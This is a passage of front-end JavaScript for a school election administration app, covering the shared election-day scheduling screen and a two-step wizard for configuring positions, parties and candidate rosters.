                <div><button type="button" class="btn btn-secondary btn-sm" onclick="cancelElectionSetup()">&larr; Election register</button><h2>Election day setup</h2><p>Choose organizations, configure their ballots, then start the selected election day together.</p></div>
                <div class="setup-progress"><strong>${readyOrganizations.length}</strong><span>of ${selectedOrganizations.length} selected ready</span></div>
            </div>
            <section class="setup-schedule" aria-labelledby="setupScheduleHeading">
                <div class="setup-section-heading"><div><h3 id="setupScheduleHeading">Shared election day</h3><p>Set one voting window for every organization in this election day.</p></div></div>
                <div class="setup-day-title"><label for="electionDayTitle">Election day title</label><input id="electionDayTitle" type="text" maxlength="120" value="${escapeHtml(electionSetupDraft.title || '')}" placeholder="e.g. 2026-2027 Election Day" onchange="electionSetupDraft.title=this.value"></div>
                <div class="setup-schedule-fields">
                    <div class="form-row"><label id="electionDayDateLabel" for="electionDayDate">Election date</label><div class="election-date-control"><input class="native-date-picker" id="electionDayDate" type="date" min="${todayDateValue()}" value="${escapeHtml(electionSetupDraft.startDate)}" tabindex="-1" aria-hidden="true" onchange="electionSetupDraft.startDate=this.value;updateElectionDateDisplay()"><button type="button" class="election-date-display" aria-labelledby="electionDayDateLabel electionDayDateDisplay" onclick="openElectionDatePicker()"><output id="electionDayDateDisplay" for="electionDayDate" aria-live="polite"></output><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><rect x="3" y="5" width="18" height="16" rx="2"/><path d="M16 3v4M8 3v4M3 11h18"/></svg></button></div><small>Written month</small></div>
                    <div class="form-row"><label id="electionStartTimeLabel" for="electionStartTime">Voting starts</label><div class="election-time-control"><input class="native-time-picker" id="electionStartTime" type="time" step="60" value="${escapeHtml(electionSetupDraft.startTime)}" tabindex="-1" aria-hidden="true" onchange="changeElectionSetupTime('startTime', this.value)"><button type="button" class="election-time-display" aria-labelledby="electionStartTimeLabel electionStartTimeDisplay" onclick="openElectionTimePicker('electionStartTime')"><output id="electionStartTimeDisplay" for="electionStartTime" aria-live="polite">${escapeHtml(electionSetupDraft.startTime ? fmtTimeOnly(electionSetupDraft.startTime) : 'Choose time')}</output><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><circle cx="12" cy="12" r="9"/><path d="M12 7v5l3 2"/></svg></button></div><small>Asia/Manila</small></div>
                    <div class="form-row"><label id="electionEndTimeLabel" for="electionEndTime">Voting ends</label><div class="election-time-control"><input class="native-time-picker" id="electionEndTime" type="time" step="60" value="${escapeHtml(electionSetupDraft.endTime)}" tabindex="-1" aria-hidden="true" onchange="changeElectionSetupTime('endTime', this.value)"><button type="button" class="election-time-display" aria-labelledby="electionEndTimeLabel electionEndTimeDisplay" onclick="openElectionTimePicker('electionEndTime')"><output id="electionEndTimeDisplay" for="electionEndTime" aria-live="polite">${escapeHtml(electionSetupDraft.endTime ? fmtTimeOnly(electionSetupDraft.endTime) : 'Choose time')}</output><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><circle cx="12" cy="12" r="9"/><path d="M12 7v5l3 2"/></svg></button></div><small>Same day · must be later</small></div>
                    <div class="form-row"><label for="electionSetupSchoolYear">School year</label><select id="electionSetupSchoolYear" onchange="changeElectionSetupSchoolYear(this.value)">${years.map(sy => `<option value="${sy.id}" ${String(electionSetupDraft.targetSchoolYearId) === String(sy.id) ? 'selected' : ''}>${escapeHtml(sy.label)}</option>`).join('')}</select><small>${escapeHtml(selectedYear ? selectedYear.label : 'Current school year')} is selected for this election day.</small></div>
                </div>
            </section>
            <section class="setup-organizations" aria-labelledby="setupOrganizationsHeading">
                <div class="setup-section-heading"><div><h3 id="setupOrganizationsHeading">Organizations</h3><p>Every selected organization needs a ready ballot before election day can start. Unchecked organizations stay out of the election day.</p></div><div class="organization-header-actions"><label class="setup-select-all"><input id="selectAllOrganizations" type="checkbox" ${selectedOrganizations.length === organizations.length ? 'checked' : ''} onchange="toggleAllOrganizations(this.checked)">Select all</label><button type="button" class="btn btn-secondary btn-sm" onclick="openElectionClonePicker()" aria-expanded="${electionCloneOpen}" ${!cloneSources.length || electionCloneApplying ? 'disabled' : ''}>Copy from past election</button></div></div>
                ${electionClonePickerHTML()}
                <div class="setup-organization-list">${organizationCards}</div>
            </section>
            <div class="setup-footer">
                <div><strong>${readyOrganizations.length} ${readyOrganizations.length === 1 ? 'election' : 'elections'} ready</strong><span>${remaining ? `${remaining} still to configure` : 'All organizations ready'} · ${escapeHtml(selectedYear ? selectedYear.label : '')} · ${escapeHtml(electionSetupDraft.startDate ? fmtDateOnly(electionSetupDraft.startDate) : 'Choose a date')} · ${escapeHtml(fmtTimeOnly(electionSetupDraft.startTime))}–${escapeHtml(fmtTimeOnly(electionSetupDraft.endTime))}</span></div>
                <div class="setup-footer-actions"><button id="saveElectionDayDraftButton" class="btn btn-secondary" onclick="saveElectionDayDraft()" ${electionDaySaving || electionCloneApplying ? 'disabled' : ''}>${electionDaySaving ? 'Saving draft…' : 'Save as draft'}</button><button class="btn btn-secondary" onclick="cancelElectionSetup()">Cancel</button><button id="startElectionDayButton" class="btn btn-primary" ${!allConfigured || electionCloneApplying || electionDaySaving ? 'disabled' : ''} onclick="startElectionDay()">Start election day</button></div>
            </div>
        </div>`;
    updateElectionDateDisplay();
}

function updateElectionDateDisplay(){
    const input = document.getElementById('electionDayDate');
    const output = document.getElementById('electionDayDateDisplay');
    if (!input || !output) return;
    output.textContent = input.value ? formatDisplayDate(input.value) : 'Choose a date';
}

function openElectionDatePicker(){
    const input = document.getElementById('electionDayDate');
    if (!input) return;
    if (typeof input.showPicker === 'function') {
        try {
            input.showPicker();
            return;
        } catch (e) { /* fall through to the native field */ }
    }
    input.focus();
    input.click();
}

function openElectionTimePicker(id){
    const input = document.getElementById(id);
    if (!input) return;
    if (typeof input.showPicker === 'function') {
        try {
            input.showPicker();
            return;
        } catch (e) { /* fall through to the native field */ }
    }
    input.focus();
    input.click();
}

function todayDateValue(){
    const now = new Date();
    return `${now.getFullYear()}-${String(now.getMonth() + 1).padStart(2, '0')}-${String(now.getDate()).padStart(2, '0')}`;
}

async function addDraftToSetup(id){
    const draft = currentElections.find(e => String(e.id) === String(id) && e.status === 'draft');
    if (!draft) { showToast('That draft is no longer available.', 'error'); return; }
    const key = organizationKey(draft.type, draft.department);
    if (organizationHasStartedElection(key)) { showToast('This organization already has an upcoming or ongoing election.', 'warning'); return; }
    const requestId = ++electionSetupRequestId;
    const setupDraft = electionSetupDraft;
    try {
        const res = await fetch(`${ELECTIONS_API}?id=${id}`);
        const data = await res.json();
        if (!res.ok || data.error) { showToast(data.error || 'Could not load this draft.', 'error'); return; }
        if (requestId !== electionSetupRequestId || (setupDraft ? electionSetupDraft !== setupDraft : !!electionSetupDraft)) return;
        if (!setupDraft) openCreateElection();
        electionSetupDraft.targetSchoolYearId = data.target_school_year_id || electionSetupDraft.targetSchoolYearId;
        electionSetupDraft.elections[key] = electionPayloadFromDetail(data);
        if (!electionSetupDraft.selectedOrganizations.includes(key)) electionSetupDraft.selectedOrganizations.push(key);
        electionSetupOriginalSnapshot = JSON.stringify(electionSetupDraft);
        renderElectionSetup();
        showToast('Draft added to the election day setup.', 'success');
    } catch (e) {
        if (requestId === electionSetupRequestId) showToast('Network error. Please try again.', 'error');
    }
}

async function openSetupOrganization(key){
    const organization = setupOrganizations().find(item => item.key === key);
    if (!organization || !electionSetupDraft) return;
    if (!electionSetupDraft.selectedOrganizations.includes(key)) {
        showToast('Select this organization before setting up its ballot.', 'warning');
        return;
    }
    if (organizationHasStartedElection(key) && !electionSetupDraft.elections[key]?.id) {
        showToast('This organization already has an upcoming or ongoing election.', 'warning');
        return;
    }
    setupEditingKey = key;
    wizardMode = 'setup';
    wizardDraft = electionSetupDraft.elections[key]
        ? electionPayloadFromDetail(electionSetupDraft.elections[key])
        : blankElectionBallot(organization.type, organization.department);
    wizardOriginalSnapshot = JSON.stringify(wizardDraft);
    wizardStep = 1;
    wizardInvalidFields = new Set();
    document.getElementById('electionSetupView').style.display = 'none';
    const wizardView = document.getElementById('electionWizardView');
    wizardView.style.display = 'block';
    renderWizard();
}

async function openElectionDayDraft(id){
    electionSetupRequestId++;
    try {
        const response = await fetch(`${ELECTIONS_API}?draft_id=${encodeURIComponent(id)}`);
        const result = await response.json();
        if (!response.ok || !result.draft?.state) {
            showToast(result.error || 'Could not open this draft.', 'error');
            return;
        }
        electionSetupDraft = {...JSON.parse(JSON.stringify(result.draft.state)), id: Number(result.draft.id)};
        electionSetupOriginalSnapshot = JSON.stringify(electionSetupDraft);
        wizardDraft = null;
        wizardOriginalSnapshot = null;
        wizardMode = 'edit';
        setupEditingKey = null;
        electionCloneOpen = false;
        electionCloneMode = 'school-year';
        electionCloneSourceId = '';
        electionCloneApplying = false;
        electionCloneApplyingDraft = null;
        document.getElementById('electionListView').style.display = 'none';
        document.getElementById('electionSetupView').style.display = 'block';
        document.getElementById('electionWizardView').style.display = 'none';
        renderElectionSetup();
    } catch (e) {
        showToast('Network error. Could not open this draft.', 'error');
    }
}

async function cancelElectionSetup(){
    const wizardChanged = wizardMode === 'setup' && wizardDraft && JSON.stringify(wizardDraft) !== wizardOriginalSnapshot;
    if ((electionSetupIsDirty() || wizardChanged) && electionSetupDraft) {
        const choice = await showElectionExitModal();
        if (!choice || choice === 'keep') return;
        if (choice === 'save' && !(await saveElectionDayDraft())) return;
    }
    electionSetupRequestId++;
    electionSetupDraft = null;
    electionSetupOriginalSnapshot = null;
    setupEditingKey = null;
    electionCloneOpen = false;
    electionCloneMode = 'school-year';
    electionCloneSourceId = '';
    electionCloneApplying = false;
    electionCloneApplyingDraft = null;
    wizardDraft = null;
    wizardOriginalSnapshot = null;
    document.getElementById('electionSetupView').style.display = 'none';
    document.getElementById('electionWizardView').style.display = 'none';
    document.getElementById('electionListView').style.display = 'block';
    await loadElectionList();
}

async function startElectionDay(){
    if (electionDayStarting) return;
    if (electionCloneApplying) return;
    if (!electionSetupDraft?.startDate) { showToast('Choose an election date.', 'warning'); return; }
    if (!/^([01]\d|2[0-3]):[0-5]\d$/.test(electionSetupDraft.startTime || '') || !/^([01]\d|2[0-3]):[0-5]\d$/.test(electionSetupDraft.endTime || '')) { showToast('Choose valid voting start and end times.', 'warning'); return; }
    if (electionSetupDraft.endTime <= electionSetupDraft.startTime) { showToast('End time must be later than start time.', 'warning'); return; }
    if (!electionDayIsReady()) { showToast('Configure every selected organization before starting election day.', 'warning'); return; }
    const configured = electionSetupDraft.selectedOrganizations
        .filter(key => electionSetupDraft.elections[key])
        .map(key => [key, electionSetupDraft.elections[key]]);
    const setupDraft = electionSetupDraft;
    const confirmed = await showConfirmModal({
        title: 'Start this election day?',
        message: `${configured.length} ${configured.length === 1 ? 'election' : 'elections'} will open from ${fmtTimeOnly(setupDraft.startTime)} to ${fmtTimeOnly(setupDraft.endTime)} on ${fmtDateOnly(setupDraft.startDate)}. Ballots lock when voting opens; results visibility remains editable.`,
        confirmLabel: 'Start election day',
        danger: false
    });
    if (!confirmed) return;
    electionDayStarting = true;
    const startButton = document.getElementById('startElectionDayButton');
    if (startButton) {
        startButton.disabled = true;
        startButton.innerHTML = '<span class="btn-spinner" aria-hidden="true"></span>Starting…';
    }
    const elections = configured.map(([, ballot]) => ({
        csrf_token: CSRF_TOKEN,
        type: ballot.type,
        department: ballot.department,
        name: ballot.name,
        results_visibility: ballot.resultsVisibility || 'after',
        parties_enabled: !!ballot.partiesEnabled,
        parties: ballot.parties || [],
        existing_id: ballot.id || undefined,
        positions: ballot.positions.map(position => ({
            title: position.title,
            winner_count: position.winner_count || 1,
            candidate_limit: position.candidate_limit || null,
            year_restriction: position.year_restriction || null,
            candidates: position.candidates.map(candidate => ({
                name: candidate.name,
                photo: candidate.photo,
                candidate_year: candidate.candidate_year,
                department: candidate.department,
                platform: candidate.platform,
                party: candidate.party
            }))
        }))
    }));
    try {
        let payload;
        if (setupDraft.id) {
            if (!(await saveElectionDayDraft({quiet: true}))) return;
            payload = {
                csrf_token: CSRF_TOKEN,
                action: 'publish',
                draft_id: setupDraft.id
            };
        } else {
            payload = {
                csrf_token: CSRF_TOKEN,
                start_date: setupDraft.startDate,
                start_time: setupDraft.startTime,
                end_time: setupDraft.endTime,
                target_school_year_id: setupDraft.targetSchoolYearId,
                elections
            };
        }
        const res = await fetch(ELECTIONS_API, {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify(payload)
        });
        const result = await res.json();
        if (!res.ok || result.error || result.success === false) { showToast(result.error || 'Could not start election day.', 'error'); return; }
        const startedCount = result.ids ? result.ids.length : configured.length;
        addLog(`Started election day for ${startedCount} organization(s) on ${fmtDateOnly(result.start_date || setupDraft.startDate)}, ${fmtTimeOnly(result.start_date || setupDraft.startDate)}–${fmtTimeOnly(result.end_date || setupDraft.startDate)}.`);
        showToast(`Election day started for ${startedCount} ${startedCount === 1 ? 'organization' : 'organizations'}.`, 'success');
        if (setupDraft.id) electionDayDrafts = electionDayDrafts.filter(draft => String(draft.id) !== String(setupDraft.id));
        electionSetupDraft = null;
        electionSetupOriginalSnapshot = null;
        await loadElectionList();
    } catch (e) {
        showToast('Network error. Please try again.', 'error');
    } finally {
        electionDayStarting = false;
        const startButton = document.getElementById('startElectionDayButton');
        if (startButton) {
            startButton.disabled = !electionSetupDraft || !electionDayIsReady() || electionCloneApplying;
            startButton.textContent = 'Start election day';
        }
    }
}

async function editElection(id){
    const record = currentElections.find(e => String(e.id) === String(id));
    if (record && electionStatusGroup(record.status) === 'ongoing') {
        showToast('An ongoing election cannot be edited.', 'warning');
        return;
    }
    try {
        const res = await fetch(`${ELECTIONS_API}?id=${id}`);
        const data = await res.json();
        if (!res.ok || data.error) { showToast(data.error || 'Could not load this election.', 'error'); return; }
        wizardMode = 'edit';
        setupEditingKey = null;
        wizardDraft = electionPayloadFromDetail(data);
        wizardStep = 1;
        wizardInvalidFields = new Set();
        wizardOriginalSnapshot = JSON.stringify(wizardDraft);
        const listView = document.getElementById('electionListView');
        const setupView = document.getElementById('electionSetupView');
        const wizardView = document.getElementById('electionWizardView');
        if (listView) listView.style.display = 'none';
        if (setupView) setupView.style.display = 'none';
        if (wizardView) {
            wizardView.style.display = 'block';
            renderWizard();
        }
    } catch (e) {
        showToast('Could not load election for editing.', 'error');
    }
}

async function cancelWizard(){
    if (wizardIsDirty() && !(await showConfirmModal({
        title: 'Discard unsaved changes?',
        message: 'You have unsaved changes in this election. Leaving now will discard them.',
        confirmLabel: 'Discard & Leave',
    }))) {
        return;
    }
    wizardDraft = null;
    wizardOriginalSnapshot = null;
    const wizardView = document.getElementById('electionWizardView');
    if (wizardView) wizardView.style.display = 'none';
    if (wizardMode === 'setup' && electionSetupDraft) {
        setupEditingKey = null;
        document.getElementById('electionSetupView').style.display = 'block';
        renderElectionSetup();
    } else {
        wizardMode = 'edit';
        const listView = document.getElementById('electionListView');
        if (listView) listView.style.display = 'block';
        await loadElectionList();
    }
}

function renderWizard(){
    const container = document.getElementById('electionWizardView');
    if (!container) return;
    if (wizardStep === 1) {
        container.innerHTML = wizardStep1HTML();
    } else if (wizardStep === 2) {
        container.innerHTML = wizardStep2HTML();
    }
}

function wizardStep1HTML(){
    const typeChoice = wizardMode === 'setup' ? `
        <div class="setup-scope-lock"><span class="eyebrow">Organization locked for this ballot</span><strong>${escapeHtml(wizardDraft.type === 'SSG' ? 'SSG · Supreme Student Government' : `${wizardDraft.department} (DSG)`)}</strong><p>Return to election day setup to choose another organization.</p></div>` : `
        <div class="type-choice-row" role="group" aria-label="Election scope">
            <button type="button" class="type-choice ${wizardDraft.type==='DSG'?'selected':''}" aria-pressed="${wizardDraft.type==='DSG'}" onclick="selectType('DSG')">
                <span class="tc-code">DSG</span>
                <span class="tc-body"><strong>Department Student Government</strong><small>Positions and candidates scoped to one faculty.</small></span>
                <span class="tc-indicator" aria-hidden="true">&rarr;</span>
            </button>
            <button type="button" class="type-choice ${wizardDraft.type==='SSG'?'selected':''}" aria-pressed="${wizardDraft.type==='SSG'}" onclick="selectType('SSG')">
                <span class="tc-code">SSG</span>
                <span class="tc-body"><strong>Supreme Student Government</strong><small>School-wide positions open to every faculty.</small></span>
                <span class="tc-indicator" aria-hidden="true">&rarr;</span>
            </button>
        </div>`;

    let setup = '';
    if (wizardDraft.type) {
        const deptField = wizardMode === 'edit' && wizardDraft.type === 'DSG' ? `
            <div class="form-row">
                <label>Faculty</label>
                <select id="w_department" class="${wizardInvalidFields.has('w_department')?'field-invalid':''}" onchange="wizardDraft.department=this.value">
                    <option value="">Select faculty</option>
                    ${departmentOptions.map(d => { const v = escapeHtml(d); return `<option value="${v}" ${wizardDraft.department===d?'selected':''}>${v}</option>`; }).join('')}
                </select>
                ${wizardInvalidFields.has('w_department') ? '<div class="field-error-msg">Select a department for this DSG election.</div>' : ''}
            </div>` : '';

        const partiesHtml = `
            <div class="wizard-section">
                <div class="wizard-section-heading"><div><h3>Political parties</h3><p>Enable party labels or keep every candidate independent.</p></div></div>
                <button type="button" class="toggle-switch ${wizardDraft.partiesEnabled?'on':''}" role="switch" aria-checked="${wizardDraft.partiesEnabled}" onclick="toggleParties()">
                    <span class="track"></span>
                    <span>${wizardDraft.partiesEnabled ? 'Party labels enabled' : 'Independent candidates only'}</span>
                </button>
                ${wizardDraft.partiesEnabled ? `
                <div class="party-input-list" id="partyInputs">
                    ${wizardDraft.parties.map((p,i) => `
                        <div class="party-input-row">
                            <input type="text" placeholder="Party ${i+1} name" maxlength="100" value="${escapeHtml(p)}" onchange="wizardDraft.parties[${i}]=this.value">
                            <button type="button" class="btn btn-danger btn-sm" title="Remove party" onclick="removePartyField(${i})">Remove</button>
                        </div>`).join('')}
                    <button class="btn btn-secondary btn-sm" onclick="addPartyField()">Add another party</button>
                </div>` : ''}
            </div>`;

        const positionsHtml = `
            <div class="wizard-section">
                <div class="wizard-section-heading"><div><h3>Position register</h3><p>Set the seats, candidate slots, and who may stand for each position.</p></div></div>
                <div class="form-row position-count-field">
                    <label>Number of positions</label>
                    <input type="number" min="1" max="20" value="${wizardDraft.positions.length || 1}" onchange="setPositionCount(this.value)">
                </div>
                <table class="pos-table" id="positionsTable">
                    <thead><tr><th scope="col">Position</th><th scope="col">Candidate slots</th><th scope="col">Seats to fill</th><th scope="col">Eligible years</th></tr></thead>
                    <tbody>
                        ${wizardDraft.positions.map((p,i) => `
                        <tr data-idx="${i}">
                            <td><input type="text" id="pos_title_${i}" class="${wizardInvalidFields.has('pos_title_'+i)?'field-invalid':''}" placeholder="e.g. President" maxlength="50" value="${escapeHtml(p.title)}" onchange="wizardDraft.positions[${i}].title=this.value"></td>
                            <td><input type="number" id="pos_cands_${i}" class="${wizardInvalidFields.has('pos_cands_'+i)?'field-invalid':''}" min="1" value="${p.candidates.length || 1}" onchange="updateCandidateCount(${i}, this.value)"></td>
                            <td><input type="number" id="pos_winners_${i}" class="${wizardInvalidFields.has('pos_winners_'+i)?'field-invalid':''}" min="1" value="${p.winner_count || 1}" onchange="wizardDraft.positions[${i}].winner_count=parseInt(this.value)||1"></td>
                            <td>
                                <select onchange="wizardDraft.positions[${i}].year_restriction=this.value">
                                    <option value="">Everyone</option>
                                    ${yearOptions.map(y => { const v = escapeHtml(y); return `<option value="${v}" ${p.year_restriction===y?'selected':''}>${v}</option>`; }).join('')}
                                </select>
                            </td>
                        </tr>`).join('')}
                    </tbody>
                </table>
                ${wizardInvalidFields.size ? '<p class="field-error-msg" style="margin-top:.6rem;">Highlighted position fields above need attention.</p>' : ''}
            </div>`;

        setup = `
            <div class="wizard-section">
                <div class="wizard-section-heading"><div><h3>Election details</h3><p>Give the contest a clear public name and confirm its school year.</p></div></div>
                ${deptField}
                <div class="form-row">
                    <label for="w_name">Election name</label>
                    <input type="text" id="w_name" class="${wizardInvalidFields.has('w_name')?'field-invalid':''}" maxlength="100" value="${escapeHtml(wizardDraft.name)}" placeholder="e.g. SSG Election 2026" oninput="wizardDraft.name=this.value">
                    ${wizardInvalidFields.has('w_name') ? '<div class="field-error-msg">Election name is required.</div>' : ''}
                </div>
                <div class="form-row">
                    <label>Target school year</label>
                    <div class="auto-sy-display">
                        ${syBadgeHtml(wizardDraft.targetSchoolYearLabel || schoolYearForSetup()?.label || '—')}
                        <span>${wizardMode === 'setup' ? 'Set once for the shared election day.' : 'This record keeps its saved school year.'}</span>
                    </div>
                </div>
            </div>
            ${partiesHtml}
            ${positionsHtml}
            <div class="wizard-footer">
                <span>${wizardMode === 'setup' ? 'Add this ballot to the shared election day.' : 'Update ballot details without changing its schedule.'}</span>
                <div>${wizardMode === 'edit' && wizardDraft.status === 'draft' ? `<button class="btn btn-secondary" onclick="saveDraftElection()">Save draft</button>` : ''}<button class="btn btn-primary" onclick="goToCandidates()">Continue to candidates &rarr;</button></div>
            </div>`;
    }

    return `
        <div class="wizard-shell">
            <aside class="wizard-stepnav" aria-label="Election setup progress">
                <div class="wizard-stepnav-head"><span>Election setup</span></div>
                <ol>
                    <li class="wizard-step active" aria-current="step"><div><strong>Contest setup</strong><small>Scope, details, and positions</small></div></li>
                    <li class="wizard-step"><div><strong>Candidate roster</strong><small>People, parties, and platforms</small></div></li>
                </ol>
                <p>${wizardMode === 'setup' ? 'Add this ballot to the election day, then configure the other organizations.' : 'Update an unfinished ballot and return to it from the register.'}</p>
            </aside>
            <div class="wizard-body">
                <div class="wizard-topbar">
                    <button class="back-btn" onclick="cancelWizard()">&larr; ${wizardMode === 'setup' ? 'Election day setup' : 'Register'}</button>
                    <div class="wizard-title"><span class="eyebrow">Contest setup</span><h2>${wizardMode === 'setup' ? 'Configure organization ballot' : (wizardDraft.id ? 'Edit election record' : 'Build a new election')}</h2></div>
                    ${wizardDraft.type ? syBadgeHtml(wizardDraft.targetSchoolYearLabel || schoolYearForSetup()?.label || '') : ''}
                </div>
                <section class="wizard-section wizard-scope">
                    <div class="wizard-section-heading"><div><h3>${wizardMode === 'setup' ? 'Election organization' : 'Choose the election scope'}</h3><p>${wizardMode === 'setup' ? 'This ballot belongs to the organization selected in election day setup.' : 'This determines who can vote and which faculty the contest represents.'}</p></div></div>
                    ${typeChoice}
                </section>
                <div id="setupSection">${setup}</div>
            </div>
        </div>
    `;
}

function selectType(type){
    if (wizardMode === 'edit') {
        wizardDraft.type = type;
        if (type === 'SSG') wizardDraft.department = '';
    }
    renderWizard();
}

function toggleParties(){
    wizardDraft.partiesEnabled = !wizardDraft.partiesEnabled;
    if (wizardDraft.partiesEnabled && wizardDraft.parties.length === 0) {
        wizardDraft.parties = ['Party 1', 'Party 2'];
    }
    renderWizard();
}
function addPartyField(){
    wizardDraft.parties.push('');
    renderWizard();
}
function removePartyField(i){
    wizardDraft.parties.splice(i, 1);
    renderWizard();
}
function setPositionCount(n){
    n = Math.max(1, Math.min(20, parseInt(n) || 1));
    const current = wizardDraft.positions;
    wizardDraft.positions = Array.from({length:n}, (_,i) => {
        if (current[i]) {
            return current[i];
        } else {
            // New position: initialize with 1 empty candidate (single-
            // candidate positions must be the easy default — see Task 9)
            return {
                title: '',
                candidates: [
                    {name:'', photo:'', candidate_year:'', department:'', platform:'', party:''}
                ],
                winner_count: 1,
                year_restriction: ''
            };
        }
    });
    renderWizard();
}
function updateCandidateCount(posIdx, n){
    n = Math.max(1, parseInt(n) || 1);
    const pos = wizardDraft.positions[posIdx];
    const current = pos.candidates || [];
    pos.candidates = Array.from({length:n}, (_,i) => current[i] || {name:'', photo:'', candidate_year:'', department:'', platform:'', party:''});
    renderWizard();
}

function goToCandidates(){
    wizardInvalidFields = new Set();
    const messages = [];

    // Read name
    const name = document.getElementById('w_name')?.value.trim();
    if (!name) { wizardInvalidFields.add('w_name'); messages.push('Election name is required.'); }
    wizardDraft.name = name || wizardDraft.name;

    // Department for DSG
    if (wizardMode === 'edit' && wizardDraft.type === 'DSG') {
        const dep = document.getElementById('w_department')?.value;
        if (!dep) { wizardInvalidFields.add('w_department'); messages.push('Select a department for DSG.'); }
        else {
            wizardDraft.department = dep;
            // Auto-fill the election's faculty onto all candidates for DSG
            wizardDraft.positions.forEach(pos => {
                if (pos.candidates) {
                    pos.candidates.forEach(cand => { cand.department = dep; });
                }
            });
        }
    }

    // Validate positions — collect every problem instead of stopping at
    // the first one, so the admin can fix everything in one pass.
    wizardDraft.positions.forEach((p,i) => {
        if (!p.title.trim()) { wizardInvalidFields.add('pos_title_'+i); messages.push(`Position #${i+1} needs a name.`); }
        const candCount = p.candidates.length;
        if (candCount < 1) { wizardInvalidFields.add('pos_cands_'+i); messages.push(`Position "${p.title || i+1}" needs at least 1 candidate.`); }
        const winners = p.winner_count || 1;
        if (winners > candCount) { wizardInvalidFields.add('pos_winners_'+i); messages.push(`Position "${p.title || i+1}" can't have more winners (${winners}) than candidates (${candCount}).`); }
    });

    if (messages.length) {
        renderWizard();
        showWizardError(messages.length === 1 ? messages[0] : `Please fix ${messages.length} issues: ${messages.join(' ')}`);
        return;
    }

    wizardStep = 2;
    renderWizard();
}

function wizardStep2HTML(){
    let sections = '';
    wizardDraft.positions.forEach((pos, key) => {
        const title = pos.title || 'Position';
        const partyOptions = ['No Party / Independent', ...(wizardDraft.parties.filter(p => p.trim()))];

        let candidatesHtml = '';
        pos.candidates.forEach((cand, ci) => {
            candidatesHtml += `
            <div class="candidate-block">
                <div class="candidate-block-heading"><span>Candidate</span><strong>${escapeHtml(cand.name || 'Unnamed candidate')}</strong></div>
                <div class="candidate-photo-row">
                    <img id="preview_${key}_${ci}" src="${escapeHtml(cand.photo || '../assets/default-avatar.svg')}" onerror="this.onerror=null;this.src='../assets/default-avatar.svg'" style="opacity:1;width:72px;height:84px;object-fit:cover;border-radius:6px;background:#e2e8f0;">
                    <div>
                        <label for="cand_photo_${key}_${ci}">Candidate photo</label>
                        <input type="file" id="cand_photo_${key}_${ci}" accept="image/*" onchange="handlePhotoUpload(event, ${key}, ${ci})">
                        <small>Portrait images work best. Stored with the candidate record.</small>
                    </div>
                </div>
                <div class="two-col">
                    <div class="form-row">
                        <label>Full Name</label>
                        <input type="text" id="cand_name_${key}_${ci}" class="${wizardInvalidFields.has('cand_name_'+key+'_'+ci)?'field-invalid':''}" maxlength="100" value="${escapeHtml(cand.name)}" onchange="wizardDraft.positions[${key}].candidates[${ci}].name=this.value">
                        ${wizardInvalidFields.has('cand_name_'+key+'_'+ci) ? '<div class="field-error-msg">Name is required.</div>' : ''}
                    </div>
                    <div class="form-row">
                        <label>Party</label>
                        ${wizardDraft.partiesEnabled ?
                            `<select onchange="wizardDraft.positions[${key}].candidates[${ci}].party=this.value">
                                ${partyOptions.map(p => `<option value="${escapeHtml(p)}" ${cand.party===p?'selected':''}>${escapeHtml(p)}</option>`).join('')}
                             </select>` :
                            `<input type="text" value="No Party / Independent" disabled>`}
                    </div>
                    <div class="form-row">
                        <label>Faculty</label>
                        ${wizardDraft.type === 'DSG' && wizardDraft.department
                            ? `<input type="text" value="${escapeHtml(wizardDraft.department)}" disabled style="background:var(--surface-2);color:var(--muted);">
                               <input type="hidden" id="cand_department_${key}_${ci}" value="${escapeHtml(wizardDraft.department)}" onchange="wizardDraft.positions[${key}].candidates[${ci}].department=this.value">`
                            : `<select id="cand_department_${key}_${ci}" class="${wizardInvalidFields.has('cand_department_'+key+'_'+ci)?'field-invalid':''}" onchange="wizardDraft.positions[${key}].candidates[${ci}].department=this.value">
                                <option value="">Select faculty</option>
                                ${departmentOptions.map(d => { const v = escapeHtml(d); return `<option value="${v}" ${cand.department===d?'selected':''}>${v}</option>`; }).join('')}
                              </select>
                              ${wizardInvalidFields.has('cand_department_'+key+'_'+ci) ? '<div class="field-error-msg">Faculty is required.</div>' : ''}`
                        }
                    </div>
                    <div class="form-row">
                        <label>Year Level</label>
                        <select onchange="wizardDraft.positions[${key}].candidates[${ci}].candidate_year=this.value">
                            ${yearOptions.map(y => { const v = escapeHtml(y); return `<option value="${v}" ${cand.candidate_year===y?'selected':''}>${v}</option>`; }).join('')}
                        </select>
                    </div>
                </div>
                <div class="form-row">
                    <label>Platform</label>
                    <textarea onchange="wizardDraft.positions[${key}].candidates[${ci}].platform=this.value">${escapeHtml(cand.platform)}</textarea>
                </div>
            </div>`;
        });

        sections += `
        <div class="wizard-section">
            <div class="wizard-section-heading"><div><h3>${escapeHtml(title)}</h3><p>${pos.candidates.length} candidate ${pos.candidates.length === 1 ? 'record' : 'records'} in this position.</p></div></div>
            ${candidatesHtml}
        </div>`;
    });

    return `
        <div class="wizard-shell">
            <aside class="wizard-stepnav" aria-label="Election setup progress">
                <div class="wizard-stepnav-head"><span>Election setup</span></div>
                <ol>
                    <li class="wizard-step complete"><div><strong>Contest setup</strong><small>Scope, details, and positions</small></div></li>
                    <li class="wizard-step active" aria-current="step"><div><strong>Candidate roster</strong><small>People, parties, and platforms</small></div></li>
                </ol>
                <p>${wizardMode === 'setup' ? 'Review this organization’s ballot before returning to the shared schedule.' : 'Review every candidate before saving. Names and faculty are required.'}</p>
            </aside>
            <div class="wizard-body">
                <div class="wizard-topbar">
                    <button class="back-btn" onclick="wizardStep=1; wizardInvalidFields=new Set(); renderWizard();">&larr; Setup</button>
                    <div class="wizard-title"><span class="eyebrow">Candidate roster</span><h2>Build the candidate roster</h2></div>
                    ${syBadgeHtml(wizardDraft.targetSchoolYearLabel || schoolYearForSetup()?.label || '')}
                    <button class="btn btn-secondary btn-sm" onclick="cancelWizard()">${wizardMode === 'setup' ? 'Back to setup' : 'Cancel'}</button>
                </div>
                ${sections}
                <div class="wizard-footer">
                    <span>Check names, faculty, and platforms.</span>
